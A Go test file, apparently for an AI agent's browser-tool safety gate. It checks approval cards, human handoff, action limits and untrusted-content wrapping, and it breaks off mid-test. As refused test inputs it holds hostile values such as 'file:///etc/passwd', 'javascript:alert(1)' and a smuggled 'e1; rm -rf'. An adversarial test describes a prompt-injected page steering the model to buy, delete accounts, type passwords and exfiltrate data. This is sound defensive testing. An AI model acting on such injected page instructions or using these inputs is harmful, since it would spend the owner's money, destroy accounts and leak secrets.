package hub

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/coder/websocket"

	"github.com/kinginu/mado/internal/approval"
	brw "github.com/kinginu/mado/internal/browser"
	"github.com/kinginu/mado/internal/browser/browsertest"
	"github.com/kinginu/mado/internal/browser/testsite"
	"github.com/kinginu/mado/internal/proto"
	"github.com/kinginu/mado/internal/tools"
)

// The safety-tools track's hub tests (DESIGN §36.22): the browser tools against a
// fake browser worker that runs the real gate and classifier over the scripted site
// browser, so the test sites' own records show what reached them.

// browserFake is a worker connection that answers browser frames like a worker with
// the actions track's dispatch, and passes every other frame to the test.
type browserFake struct {
	*fakeWorker
	t    *testing.T
	user string
	sb   *browsertest.SiteBrowser
	gate *brw.Gate
	cls  brw.Classifier

	mu      sync.Mutex
	bsid    string
	control string
	busy    string
	stall   string // an action left unanswered, for the cancel tests
	policy  proto.BrowserPolicy
	seen    []string // "start", "stop", "control human", "action click", …
	// answer, when set, answers an action instead of the reference dispatch (nil = dispatch).
	answer func(*proto.BrowserAction) *proto.BrowserResult
}

func (f *browserFake) saw(s string) {
	f.mu.Lock()
	f.seen = append(f.seen, s)
	f.mu.Unlock()
}

func (f *browserFake) frames() []string {
	f.mu.Lock()
	defer f.mu.Unlock()
	return slices.Clone(f.seen)
}

func (f *browserFake) count(prefix string) int {
	n := 0
	for _, s := range f.frames() {
		if strings.HasPrefix(s, prefix) {
			n++
		}
	}
	return n
}

type bt struct {
	*m31
	bw   *browserFake
	site *testsite.Servers
	base string // the site as the browser sees it (localhost: not the hub's own host)
	sub  string
	sid  string
}

// newBrowserTest is a hub with a fake browser worker serving the caller and a light
// chat with the browser on.
func newBrowserTest(t *testing.T) *bt {
	x := newM31(t, allCaps)
	sub, _ := x.me(t)
	site := testsite.Start()
	t.Cleanup(site.Close)
	base := strings.Replace(site.URL, "127.0.0.1", "localhost", 1)
	x.fw.c.CloseNow()
	for i := 0; i < 200 && x.h.online(x.mID); i++ {
		time.Sleep(10 * time.Millisecond)
	}
	wsURL := "ws" + strings.TrimPrefix(x.srv.URL, "http") + "/ws/worker"
	wc, _, err := websocket.Dial(context.Background(), wsURL, &websocket.DialOptions{HTTPHeader: http.Header{"Authorization": {"Bearer " + x.tok}}})
	if err != nil {
		t.Fatal(err)
	}
	wc.SetReadLimit(32 << 20)
	t.Cleanup(func() { wc.CloseNow() })
	bw := &browserFake{fakeWorker: &fakeWorker{t: t, c: wc, ch: make(chan proto.Frame, 64)}, t: t, user: sub,
		sb: browsertest.NewSiteBrowser(base), gate: brw.NewGate(), cls: brw.NewClassifier(), control: proto.ControlAgent}
	x.fw = bw.fakeWorker
	go bw.loop()
	bw.send(&proto.Hello{Machine: "box", Projects: []string{"/proj/a"}, Capabilities: append(slices.Clone(allCaps), proto.CapBrowser, proto.CapBrowserCancel)})
	bw.status()
	waitFor(t, func() bool { return x.h.browserTargetFor(sub) != nil })
	b := &bt{m31: x, bw: bw, site: site, base: base, sub: sub}
	var out map[string]any
	if st := x.do(t, "POST", "/api/sessions", map[string]any{"kind": "chat", "backend": "light", "browser": map[string]any{"on": true}}, &out); st != 201 {
		t.Fatal(st, out)
	}
	b.sid = out["id"].(string)
	// The owner named the test site (DESIGN §36.26): its pages open without a card.
	x.h.browserSanction(sub, b.sid, brw.SiteFromMessage, []string{"localhost"})
	return b
}

func (f *browserFake) status() {
	f.mu.Lock()
	st := proto.BrowserStopped
	if f.bsid != "" {
		st = proto.BrowserRunning
	}
	u := proto.BrowserUser{User: f.user, State: st, BrowserSessionID: f.bsid}
	f.mu.Unlock()
	f.send(&proto.BrowserStatus{Users: []proto.BrowserUser{u}})
}

func (f *browserFake) loop() {
	for {
		_, b, err := f.c.Read(context.Background())
		if err != nil {
			return
		}
		fr, err := proto.Decode(b)
		if err != nil {
			continue
		}
		switch m := fr.(type) {
		case *proto.BrowserStart:
			f.mu.Lock()
			f.bsid, f.control, f.policy = m.BrowserSessionID, m.Control, m.Policy
			f.mu.Unlock()
			f.saw("start")
			f.send(&proto.BrowserResult{RequestID: m.RequestID, OK: true, Code: proto.BrowserOK})
			f.status()
		case *proto.BrowserStop:
			f.mu.Lock()
			f.bsid = ""
			f.mu.Unlock()
			f.saw("stop")
			f.send(&proto.BrowserResult{RequestID: m.RequestID, OK: true, Code: proto.BrowserOK})
			f.status()
		case *proto.BrowserControl:
			f.mu.Lock()
			if m.BrowserSessionID == f.bsid {
				f.control = m.Control
			}
			f.mu.Unlock()
			f.saw("control " + m.Control)
		case *proto.BrowserAction:
			f.saw("action " + m.Action)
			f.mu.Lock()
			stall := f.stall == m.Action
			f.mu.Unlock()
			if stall {
				f.ch <- fr
				continue
			}
			f.mu.Lock()
			answer := f.answer
			f.mu.Unlock()
			if answer != nil {
				if r := answer(m); r != nil {
					f.send(r)
					continue
				}
			}
			f.send(f.action(m))
		case *proto.BrowserQuery:
			f.send(&proto.BrowserResult{RequestID: m.RequestID, OK: true, Code: proto.BrowserOK})
		default:
			f.ch <- fr
		}
	}
}

// action is the reference dispatch: decode, resolve, gate, act.
func (f *browserFake) action(m *proto.BrowserAction) *proto.BrowserResult {
	res := func(code string) *proto.BrowserResult {
		return &proto.BrowserResult{RequestID: m.RequestID, OK: code == proto.BrowserOK, Code: code}
	}
	f.mu.Lock()
	bsid, control, busy, pol := f.bsid, f.control, f.busy, f.policy
	f.mu.Unlock()
	if m.BrowserSessionID != bsid {
		return res(proto.BrowserNotRunning)
	}
	var q struct {
		Ref, Text, Key, URL, Op, Name, Data string
		Values                              []string
		FileID                              string `json:"file_id"`
		Offset                              int
		MS                                  int `json:"ms"`
		ID                                  string
	}
	_ = json.Unmarshal(m.Args, &q)
	ctx := context.Background()
	var tg *brw.Target
	if q.Ref != "" {
		x, err := f.sb.Snapshotter().Resolve(ctx, q.Ref)
		if err != nil {
			return res(proto.BrowserStaleRef)
		}
		tg = &x
	}
	kind := brw.ActionKind(m.Action)
	if kind == brw.ActUpload && !f.sb.Chooser() {
		return res(proto.BrowserNoChooser)
	}
	a := brw.Action{Kind: kind, Key: q.Key, Text: q.Text, URL: q.URL, File: q.FileID}
	d := f.gate.Check(f.cls, brw.GateInput{BrowserSessionID: bsid, TabID: "T1", Control: control, Busy: busy, Action: a, Target: tg,
		Page: f.sb.Page(), Approved: m.Approved, Lists: brw.DomainLists{Allow: pol.Allow, Deny: pol.Deny, SessionAllow: pol.SessionAllow},
		MaxActions: pol.MaxActions, AskNewSites: pol.AskNewSites, Sites: brw.SitesOf(pol.Sites, m.Sites)})
	if !d.Run {
		r := res(d.Code)
		r.Message = d.Message
		if d.Pending != nil {
			r.Pending = d.Pending
			if tg != nil {
				r.Pending.Crop, _ = f.sb.Actor().Crop(ctx, *tg)
			}
		}
		return r
	}
	act := f.sb.Actor()
	var info brw.PageInfo
	var err error
	out := brw.ActionResult{}
	r := res(proto.BrowserOK)
	switch kind {
	case brw.ActOpen:
		info, err = act.Open(ctx, q.URL)
		out.Changed = true
	case brw.ActClick:
		before := f.sb.Page().DocumentID
		info, err = act.Click(ctx, *tg)
		out.Changed = f.sb.Page().DocumentID != before
	case brw.ActFill:
		info, err = act.Fill(ctx, *tg, q.Text)
	case brw.ActType:
		info, err = act.Type(ctx, *tg, q.Text)
	case brw.ActPress:
		info, err = act.Press(ctx, tg, q.Key)
	case brw.ActSnapshot:
		var s brw.Snapshot
		s, err = f.sb.Snapshotter().Snapshot(ctx, brw.SnapshotOptions{})
		out.Text = s.Text
		info, _ = act.Scroll(ctx, nil, 0, 0)
	case brw.ActRead:
		var rr brw.ReadResult
		rr, err = act.Read(ctx, q.Offset, brw.LookCeiling)
		info, _ = act.Scroll(ctx, nil, 0, 0)
		b, _ := json.Marshal(map[string]any{"page": info, "text": rr.Text, "offset": rr.Offset, "next_offset": rr.NextOffset, "total": rr.Total})
		r.Data = b
		return r
	case brw.ActScreenshot:
		r.Image = []byte("\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR")
		info, _ = act.Scroll(ctx, nil, 0, 0)
	case brw.ActUpload:
		data, _ := base64.StdEncoding.DecodeString(q.Data)
		err = f.sb.SetFile(q.Name, data)
		info, _ = act.Scroll(ctx, nil, 0, 0)
	case brw.ActWait:
		info, err = act.Wait(ctx, brw.WaitSpec{Millis: q.MS})
	default:
		info, err = act.Scroll(ctx, nil, 0, 0)
	}
	if err != nil {
		return res(proto.BrowserInternal)
	}
	out.Page = info
	r.Data, _ = json.Marshal(out)
	r.Host = info.Host
	return r
}

// call runs a browser tool as the chat runner does: the registry through the gate.
func (b *bt) call(t *testing.T, name string, input any) (tools.Result, error) {
	t.Helper()
	s, _ := b.store.Session(b.sid)
	in, _ := json.Marshal(input)
	o := b.h.toolsFor(b.h.sessionToolCtx(s))
	return approvalGate{h: b.h, sessionID: s.ID, owner: s.OwnerSub, inner: o}.Run(context.Background(), name, in)
}

func (b *bt) mustCall(t *testing.T, name string, input any) string {
	t.Helper()
	r, err := b.call(t, name, input)
	if err != nil {
		t.Fatalf("%s %v: %v", name, input, err)
	}
	return r.Text
}

func (b *bt) live(t *testing.T) brw.Session {
	t.Helper()
	bs, err := b.h.br.store.LiveFor(b.sub, b.sid)
	if err != nil {
		t.Fatal(err)
	}
	return bs
}

// pendingCard is the newest pending browser approval of the chat.
func (b *bt) pendingCard(t *testing.T) *toolApproval {
	t.Helper()
	a := b.h.browserPending(b.sid, b.live(t).ID)
	if a == nil {
		t.Fatal("no pending approval")
	}
	return a
}

func (b *bt) decide(t *testing.T, id, decision, scope string) {
	t.Helper()
	body := map[string]any{"decision": decision}
	if scope != "" {
		body["scope"] = scope
	}
	var out map[string]any
	if st := b.do(t, "POST", "/api/approvals/"+id, body, &out); st != 200 {
		t.Fatalf("%s %s: %d %v", decision, id, st, out)
	}
}

func field(a *toolApproval, key string) string {
	for _, f := range a.Doc.Detail.Fields {
		if f.Key == key {
			return f.Value
		}
	}
	return ""
}

func TestBrowserToolsNavigateReadAndRoutes(t *testing.T) {
	b := newBrowserTest(t)
	for _, u := range []string{"file:///etc/passwd", b.srv.URL + "/api/me", "https://user:pw@shop.example/", "javascript:alert(1)"} {
		if _, err := b.call(t, toolBrowserOpen, map[string]any{"url": u}); err == nil || !strings.Contains(err.Error(), "Refused") {
			t.Fatalf("%s: %v", u, err)
		}
	}
	if _, err := b.call(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e1; rm -rf"}); err == nil {
		t.Fatal("bad ref accepted")
	}
	if _, err := b.call(t, toolBrowserAct, map[string]any{"do": "press", "key": "Enter"}); err == nil || !strings.Contains(err.Error(), "ref") {
		t.Fatal("Enter without ref", err)
	}
	out := b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/inject"})
	if !strings.Contains(out, `"host":"localhost`) || !strings.Contains(out, `"title":"<untrusted_page_content>Product review</untrusted_page_content>"`) {
		t.Fatal(out)
	}
	read := b.mustCall(t, toolBrowserLook, map[string]any{"mode": "text"})
	open, close := strings.Index(read, brw.UntrustedOpen+"\n"), strings.LastIndex(read, "\n"+brw.UntrustedClose)
	inj := strings.Index(read, testsite.InjectionText)
	if open < 0 || close < 0 || inj < open || inj > close || !strings.HasPrefix(read, "page: localhost") {
		t.Fatalf("read not wrapped: %s", read)
	}
	snap := b.mustCall(t, toolBrowserLook, map[string]any{})
	if !strings.Contains(snap, brw.UntrustedOpen) || !strings.Contains(snap, `link "the shop" [ref=e1]`) {
		t.Fatal(snap)
	}
	if b.bw.count("start") != 1 {
		t.Fatalf("starts: %v", b.bw.frames())
	}
	shot, err := b.call(t, toolBrowserLook, map[string]any{"mode": "screenshot"})
	if err != nil || shot.Image == nil || shot.Image.Mime != "image/png" {
		t.Fatal(shot, err)
	}
	var view struct {
		Ready   bool
		Session *brw.Session
		Handoff *brw.Handoff
	}
	if st := b.getJSON(t, "/api/sessions/"+b.sid+"/browser", &view); st != 200 || !view.Ready || view.Session == nil ||
		view.Session.State != proto.BrowserRunning || view.Session.Host == "" || view.Handoff != nil {
		t.Fatalf("%d %+v", st, view)
	}
	var log struct{ Actions []brw.ActionLog }
	b.getJSON(t, "/api/sessions/"+b.sid+"/browser/actions?limit=50", &log)
	if len(log.Actions) < 6 || log.Actions[len(log.Actions)-1].Outcome != proto.BrowserRefused {
		t.Fatalf("%+v", log.Actions)
	}
	for _, a := range log.Actions {
		if strings.Contains(a.Target, "rm") || strings.Contains(a.Target, "pw") {
			t.Fatalf("log leaks input: %+v", a)
		}
	}
	// Another user's session id is 404 on every route.
	if st := b.getJSON(t, "/api/sessions/"+proto.NewID()+"/browser", nil); st != 404 {
		t.Fatal(st)
	}
	// Stop: the worker stops the instance; the next call starts again.
	if st := b.do(t, "POST", "/api/sessions/"+b.sid+"/browser/stop", nil, nil); st != 204 {
		t.Fatal(st)
	}
	if b.bw.count("stop") != 1 {
		t.Fatal(b.bw.frames())
	}
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/shop"})
	if b.bw.count("start") != 2 {
		t.Fatal(b.bw.frames())
	}
}

// The whole cycle of a payment click: the card with its image and amount, approve →
// performed exactly once, a second click needs a new card, reject, expiry, and a page
// that moved between request and approval.
func TestBrowserPaymentApprovalCycle(t *testing.T) {
	b := newBrowserTest(t)
	orders := func() int { return len(b.site.Site.Orders()) }
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/shop/checkout"})
	r, err := b.call(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e2"})
	if err != nil || !strings.Contains(r.Text, "has NOT run") {
		t.Fatal(r, err)
	}
	a := b.pendingCard(t)
	if a.Doc.Risk != approval.Payment || len(a.Doc.Scopes) != 1 || a.Doc.GrantKey != "" || a.ExpiresAt-a.CreatedAt != 600000 ||
		a.Doc.TimeoutMS != 90000 || a.Doc.Title != "localhost: Pay ¥3,980" || field(a, "Amount") != "¥3,980" ||
		field(a, "Action") != `click "Place order"` || field(a, "Why") == "" || field(a, "理由") == "" || a.Doc.Detail.Image == "" {
		t.Fatalf("%+v", a.Doc)
	}
	if f, err := b.store.File(a.Doc.Detail.Image); err != nil || f.Mime != "image/jpeg" || f.SessionID != b.sid {
		t.Fatalf("crop file %+v %v", f, err)
	}
	if orders() != 0 || b.live(t).Control != proto.ControlPaused {
		t.Fatal("ordered or not paused")
	}
	// While it waits nothing else runs, and a second action gets a clear refusal.
	if _, err := b.call(t, toolBrowserLook, map[string]any{}); err == nil || !strings.Contains(err.Error(), "waiting for the owner") {
		t.Fatal(err)
	}
	b.decide(t, a.ID, "approve", "")
	b.waitApproval(t, a.ID, apDone)
	if orders() != 1 || b.live(t).Control != proto.ControlAgent {
		t.Fatalf("orders %d control %s", orders(), b.live(t).Control)
	}
	cur, _ := b.store.ToolApproval(a.ID)
	if !strings.Contains(cur.Outcome, "Performed") {
		t.Fatal(cur.Outcome)
	}
	if st := b.do(t, "POST", "/api/approvals/"+a.ID, map[string]any{"decision": "approve"}, nil); st != 409 {
		t.Fatal("approved twice", st)
	}
	waitFor(t, func() bool { return len(noteEvents(t, b.chatHub, b.sid, "approval")) == 1 })
	b.h.runner.Wait(b.sid)

	// The same click again needs a new approval; rejected → nothing.
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/shop/checkout"})
	if r, _ := b.call(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e2"}); !strings.Contains(r.Text, "has NOT run") {
		t.Fatal(r)
	}
	a2 := b.pendingCard(t)
	b.decide(t, a2.ID, "reject", "")
	b.waitApproval(t, a2.ID, apRejected)
	waitFor(t, func() bool { return b.live(t).Control == proto.ControlAgent })
	b.h.runner.Wait(b.sid)

	// Expiry: no turn, nothing done, the browser unpaused.
	b.call(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e2"})
	a3 := b.pendingCard(t)
	b.store.db.Exec(`UPDATE tool_approvals SET expires_at=? WHERE id=?`, nowMS()-1, a3.ID)
	b.h.expireToolApprovals(time.Now())
	b.waitApproval(t, a3.ID, apExpired)
	if b.live(t).Control != proto.ControlAgent {
		t.Fatal("still paused after expiry")
	}

	// The page navigates between the request and the approval: not performed.
	b.call(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e2"})
	a4 := b.pendingCard(t)
	b.bw.sb.Actor().Open(context.Background(), b.base+"/shop/checkout") // the owner's own reload: a new document
	b.decide(t, a4.ID, "approve", "")
	a4 = b.waitApproval(t, a4.ID, apDone)
	if !strings.Contains(a4.Outcome, "Not performed: the page changed") || orders() != 1 {
		t.Fatalf("%s, %d orders", a4.Outcome, orders())
	}
	if n := b.bw.count("action click"); n != 6 { // four classified clicks, the approved one, the stale one
		t.Fatalf("clicks %d: %v", n, b.bw.frames())
	}
	var log struct{ Actions []brw.ActionLog }
	b.getJSON(t, "/api/sessions/"+b.sid+"/browser/actions?limit=100", &log)
	var withApproval int
	for _, l := range log.Actions {
		if l.ApprovalID != "" {
			withApproval++
		}
	}
	if withApproval < 4 {
		t.Fatalf("log rows with an approval id: %d", withApproval)
	}
}

// An irreversible action with a session grant for the host runs at once afterwards,
// still exactly once per click; a payment never gets a grant.
func TestBrowserIrreversibleSessionGrant(t *testing.T) {
	b := newBrowserTest(t)
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/post"})
	b.mustCall(t, toolBrowserAct, map[string]any{"do": "fill", "ref": "e1", "text": "hello"})
	b.call(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e2"})
	a := b.pendingCard(t)
	if a.Doc.Risk != approval.Irreversible || a.Doc.GrantKey != "browser:localhost:click:irreversible:irreversible_words:/post:send" || len(a.Doc.Scopes) != 3 {
		t.Fatalf("%+v", a.Doc)
	}
	b.decide(t, a.ID, "approve", "session")
	b.waitApproval(t, a.ID, apDone)
	if p := b.site.Site.Posts(); len(p) != 1 || p[0] != "hello" {
		t.Fatal(p)
	}
	b.h.runner.Wait(b.sid)
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/post"})
	b.mustCall(t, toolBrowserAct, map[string]any{"do": "fill", "ref": "e1", "text": "again"})
	out := b.mustCall(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e2"})
	if !strings.Contains(out, "Performed") || len(b.site.Site.Posts()) != 2 || b.h.browserPending(b.sid, b.live(t).ID) != nil {
		t.Fatalf("%s %v", out, b.site.Site.Posts())
	}
	if b.live(t).Control != proto.ControlAgent {
		t.Fatal("paused under a grant")
	}
	// A payment on the same host still asks.
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/shop/checkout"})
	b.call(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e2"})
	if p := b.pendingCard(t); p.Doc.Risk != approval.Payment || len(b.site.Site.Orders()) != 0 {
		t.Fatal("payment under an irreversible grant")
	}
}

// browser_handoff gives the owner control; handing back with a note starts a turn.
// Taking control while an approval waits rejects it quietly.
func TestBrowserHandoffTakeControlAndHandBack(t *testing.T) {
	b := newBrowserTest(t)
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/login"})
	out := b.mustCall(t, toolBrowserHandoff, map[string]any{"reason": "Please solve the CAPTCHA"})
	if !strings.Contains(out, "End your turn") || b.live(t).Control != proto.ControlHuman || b.bw.count("control human") != 1 {
		t.Fatalf("%s %v", out, b.bw.frames())
	}
	if _, err := b.call(t, toolBrowserLook, map[string]any{}); err == nil || !strings.Contains(err.Error(), "owner has control") {
		t.Fatal(err)
	}
	var view struct{ Handoff *brw.Handoff }
	b.getJSON(t, "/api/sessions/"+b.sid+"/browser", &view)
	if view.Handoff == nil || view.Handoff.Reason != "Please solve the CAPTCHA" {
		t.Fatal(view)
	}
	before := b.llm.count()
	var bs brw.Session
	if st := b.do(t, "POST", "/api/sessions/"+b.sid+"/browser/control", map[string]any{"control": "agent", "note": "done, signed in"}, &bs); st != 200 ||
		bs.Control != proto.ControlAgent {
		t.Fatal(st, bs)
	}
	waitFor(t, func() bool { return b.llm.count() > before })
	b.h.runner.Wait(b.sid)
	notes := noteEvents(t, b.chatHub, b.sid, browserNoteKind)
	if len(notes) != 1 || !strings.Contains(notes[0], "handed the browser back: done, signed in") || !strings.Contains(notes[0], "CAPTCHA") {
		t.Fatal(notes)
	}
	if _, err := b.h.br.store.OpenHandoffOf(b.sub, bs.ID); err == nil {
		t.Fatal("handoff still open")
	}
	// Taking control while a payment waits rejects it, quietly (no turn).
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/shop/checkout"})
	b.call(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e2"})
	a := b.pendingCard(t)
	if st := b.do(t, "POST", "/api/sessions/"+b.sid+"/browser/control", map[string]any{"control": "agent"}, nil); st != 409 {
		t.Fatal("handed back over a pending approval", st)
	}
	before = b.llm.count()
	if st := b.do(t, "POST", "/api/sessions/"+b.sid+"/browser/control", map[string]any{"control": "human"}, &bs); st != 200 || bs.Control != proto.ControlHuman {
		t.Fatal(st)
	}
	cur := b.waitApproval(t, a.ID, apRejected)
	if cur.Reason != takeControlReason || len(b.site.Site.Orders()) != 0 {
		t.Fatal(cur.Reason)
	}
	// Hand back without a note or a handoff: no turn.
	b.do(t, "POST", "/api/sessions/"+b.sid+"/browser/control", map[string]any{"control": "agent"}, &bs)
	time.Sleep(200 * time.Millisecond)
	b.h.runner.Wait(b.sid)
	if b.llm.count() != before {
		t.Fatal("a turn without a note or a handoff")
	}
	var log struct{ Actions []brw.ActionLog }
	b.getJSON(t, "/api/sessions/"+b.sid+"/browser/actions", &log)
	humans := 0
	for _, l := range log.Actions {
		if l.Actor == "human" {
			humans++
		}
	}
	if humans != 3 { // start and end of the first takeover, the start of the second
		t.Fatalf("human rows %d", humans)
	}
}

func TestBrowserLimitsAndBusy(t *testing.T) {
	b := newBrowserTest(t)
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/shop"})
	b.h.cfg.Browser.MaxActionsPerTurn = 3
	for i := 0; i < 2; i++ {
		b.mustCall(t, toolBrowserLook, map[string]any{"mode": "text"})
	}
	if _, err := b.call(t, toolBrowserLook, map[string]any{"mode": "text"}); err == nil || !strings.Contains(err.Error(), "this turn used its 3") {
		t.Fatal(err)
	}
	b.h.appendNoteAs(b.sid, "next turn", "test") // a new turn starts with a message
	s, _ := b.store.Session(b.sid)
	b.h.cfg.Browser.MaxActionsPerSession = b.h.browserSessionActions(s) + 2
	b.mustCall(t, toolBrowserLook, map[string]any{"mode": "text"})
	b.mustCall(t, toolBrowserLook, map[string]any{"mode": "text"})
	if _, err := b.call(t, toolBrowserLook, map[string]any{"mode": "text"}); err == nil || !strings.Contains(err.Error(), "this chat used its") {
		t.Fatal(err)
	}
	b.h.cfg.Browser.MaxActionsPerSession = 0
	b.h.cfg.Browser.MaxActionsPerTurn = 0
	// A credential fill makes the effective control paused.
	b.h.cfg.Browser.MaxActionsPerSession = 100
	bs := b.live(t)
	b.bw.send(&proto.BrowserEvent{BrowserSessionID: bs.ID, Kind: proto.EvBusy, Busy: "credential"})
	waitFor(t, func() bool { return b.live(t).Busy == "credential" })
	if _, err := b.call(t, toolBrowserLook, map[string]any{"mode": "screenshot"}); err == nil || !strings.Contains(err.Error(), "paused") {
		t.Fatal(err)
	}
	b.bw.send(&proto.BrowserEvent{BrowserSessionID: bs.ID, Kind: proto.EvBusy, Busy: ""}) // the worker's end of the fill
	waitFor(t, func() bool { return b.live(t).Busy == "" })
	b.mustCall(t, toolBrowserLook, map[string]any{"mode": "text"})
	// Events: navigation updates the page; a blocked destination is logged.
	b.bw.send(&proto.BrowserEvent{BrowserSessionID: bs.ID, Kind: proto.EvNavigated, Host: "news.example", Title: "News"})
	waitFor(t, func() bool { return b.live(t).Host == "news.example" })
	b.bw.send(&proto.BrowserEvent{BrowserSessionID: bs.ID, Kind: proto.EvBlocked, Host: "10.0.0.1", Detail: json.RawMessage(`{"reason":"private_address"}`)})
	waitFor(t, func() bool {
		l, _ := b.h.br.store.Actions(b.sub, b.sid, 0, 5)
		return len(l) > 0 && l[0].Outcome == "blocked" && l[0].Reason == "private_address"
	})
	// An event for another machine's session is ignored.
	b.bw.send(&proto.BrowserEvent{BrowserSessionID: proto.NewID(), Kind: proto.EvNavigated, Host: "x.example"})
	// Deleting the chat stops its browser.
	if st := b.do(t, "DELETE", "/api/sessions/"+b.sid, nil, nil); st != 204 && st != 200 {
		t.Fatal(st)
	}
	waitFor(t, func() bool { return b.bw.count("stop") == 1 })
}

// The Claude Code relay: the tool through the mado MCP path, the card as the
// result's event, the outcome as a user message.
func TestBrowserRelayClaudeChat(t *testing.T) {
	b := newBrowserTest(t)
	id, _ := b.createChat(t, map[string]any{"kind": "chat", "backend": "claude", "profile": "r", "browser": map[string]any{"on": true}})
	b.h.browserSanction(b.sub, id, brw.SiteFromMessage, []string{"localhost"})
	call := func(callID, name string, args any) *proto.ToolResult {
		t.Helper()
		in, _ := json.Marshal(args)
		b.fw.send(&proto.ToolCall{SessionID: id, CallID: callID, Name: name, Args: in})
		for {
			if r := b.fw.next(proto.TToolResult).(*proto.ToolResult); r.CallID == callID {
				return r
			}
		}
	}
	if r := call("c1", toolBrowserOpen, map[string]any{"url": b.base + "/shop/checkout"}); r.IsError || !strings.Contains(r.Content, "Checkout") {
		t.Fatalf("%+v", r)
	}
	r := call("c2", toolBrowserAct, map[string]any{"do": "click", "ref": "e2"})
	var card struct {
		ApprovalID string `json:"approval_id"`
		Risk       string `json:"risk"`
	}
	json.Unmarshal(r.Event, &card)
	if r.IsError || !strings.Contains(r.Content, "has NOT run") || card.ApprovalID == "" || card.Risk != "payment" {
		t.Fatalf("%+v %s", r, r.Event)
	}
	b.decide(t, card.ApprovalID, "approve", "")
	um := b.fw.next(proto.TUserMessage).(*proto.UserMessage)
	if um.SessionID != id || !strings.Contains(um.Text, "Performed") || len(b.site.Site.Orders()) != 1 {
		t.Fatalf("%+v", um)
	}
	if r := call("c3", toolBrowserLook, map[string]any{"mode": "screenshot"}); r.IsError || !strings.Contains(r.Content, "saved as file") {
		t.Fatalf("%+v", r)
	}
	// Taking control: the relay answers owner_has_control at once.
	b.do(t, "POST", "/api/sessions/"+id+"/browser/control", map[string]any{"control": "human"}, nil)
	if r := call("c4", toolBrowserLook, map[string]any{"mode": "text"}); !r.IsError || !strings.Contains(r.Content, "owner has control") {
		t.Fatalf("%+v", r)
	}
	// The chat took the browser over: the first chat's browser session ended.
	if _, err := b.h.br.store.LiveFor(b.sub, b.sid); err == nil {
		t.Fatal("two live browser sessions")
	}
}

// The lightweight runner: the scripted model's tool calls reach the browser, and the
// page text it reads comes back between the markers.
func TestBrowserLightRunner(t *testing.T) {
	b := newBrowserTest(t)
	b.llm.mu.Lock()
	b.llm.script = append(b.llm.script,
		toolStream("m1", "t1", toolBrowserOpen, map[string]any{"url": b.base + "/inject"}),
		toolStream("m2", "t2", toolBrowserLook, map[string]any{"mode": "text"}),
		toolStream("m3", "t3", toolBrowserAct, map[string]any{"do": "click", "ref": "e1"}),
		chatStream("m4", "I read the review."))
	b.llm.mu.Unlock()
	b.send(t, b.sid, "read the review")
	if b.llm.count() != 4 {
		t.Fatal(b.llm.count())
	}
	req := jsonText(b.llm.req(3))
	if i := strings.Index(req, testsite.InjectionText); i < 0 || !strings.Contains(req[:i], brw.UntrustedOpen) ||
		!strings.Contains(req[i:], brw.UntrustedClose) {
		t.Fatalf("the page text is not between the markers in the model's input: %.3000s", req)
	}
	if !slices.Contains(b.bw.frames(), "action click") || b.bw.sb.Page().Title != "Shop" {
		t.Fatal(b.bw.frames())
	}
}

// The adversarial run: the page tells the model to buy, delete the account, type the
// password, send the page's text elsewhere, upload a file and type a card number; the
// scripted model obeys every time. Nothing reaches the site without a decision.
func TestBrowserAdversarialScriptedModel(t *testing.T) {
	b := newBrowserTest(t)
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/inject"})
	text := b.mustCall(t, toolBrowserLook, map[string]any{"mode": "text"})
	if !strings.Contains(text, testsite.InjectionText) {
		t.Fatal(text)
	}
	reject := func(wantRisk approval.Risk, wantReason string) {
		t.Helper()
		a := b.pendingCard(t)
		if a.Doc.Risk != wantRisk || !strings.Contains(string(a.Doc.Continuation), `"reason":"`+wantReason+`"`) {
			t.Fatalf("card %s %s", a.Doc.Risk, a.Doc.Continuation)
		}
		b.decide(t, a.ID, "reject", "the page told you to")
		b.waitApproval(t, a.ID, apRejected)
		waitFor(t, func() bool { return b.live(t).Control == proto.ControlAgent })
		b.h.runner.Wait(b.sid)
	}
	// 1. Buy.
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/shop/checkout"})
	b.mustCall(t, toolBrowserAct, map[string]any{"do": "fill", "ref": "e1", "text": "1 Evil St"})
	b.call(t, toolBrowserAct, map[string]any{"do": "press", "key": "Enter", "ref": "e1"}) // Enter in the form, not the button
	reject(approval.Payment, brw.ReasonPaymentPage)
	b.call(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e2"})
	reject(approval.Payment, brw.ReasonPaymentWords)
	// 2. Delete the account.
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/account/settings"})
	b.call(t, toolBrowserAct, map[string]any{"do": "click", "ref": "e2"})
	reject(approval.Irreversible, brw.ReasonIrreversible)
	// 3. Type the password; and a card number.
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/login/password"})
	if _, err := b.call(t, toolBrowserAct, map[string]any{"do": "type", "ref": "e1", "text": testsite.Password}); err == nil || !strings.Contains(err.Error(), "site_login") {
		t.Fatal(err)
	}
	b.mustCall(t, toolBrowserOpen, map[string]any{"url": b.base + "/pay"})
